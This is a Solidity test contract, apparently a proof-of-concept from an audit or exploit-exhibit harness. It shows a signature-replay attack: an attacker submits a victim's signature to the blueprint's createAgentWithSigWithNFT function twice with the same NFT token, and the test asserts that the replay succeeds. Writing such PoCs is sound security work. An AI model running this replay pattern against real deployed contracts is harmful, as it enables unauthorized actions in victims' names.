// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_102_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        nft.mint(victim, 1);

        bytes32 pid = keccak256("testProject");
        string memory proposal = "proposal";
        string memory serverURL = "server";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // First use: attacker submits victim's signature
        vm.prank(attacker);
        blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), serverURL, sig, 1);

        // Replay: same signature, same tokenId
        vm.prank(attacker);
        bool success = true;
        try blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), serverURL, sig, 1) {
            // replay succeeded
        } catch {
            success = false;
        }
        assertTrue(success, "replay failed");
    }
}
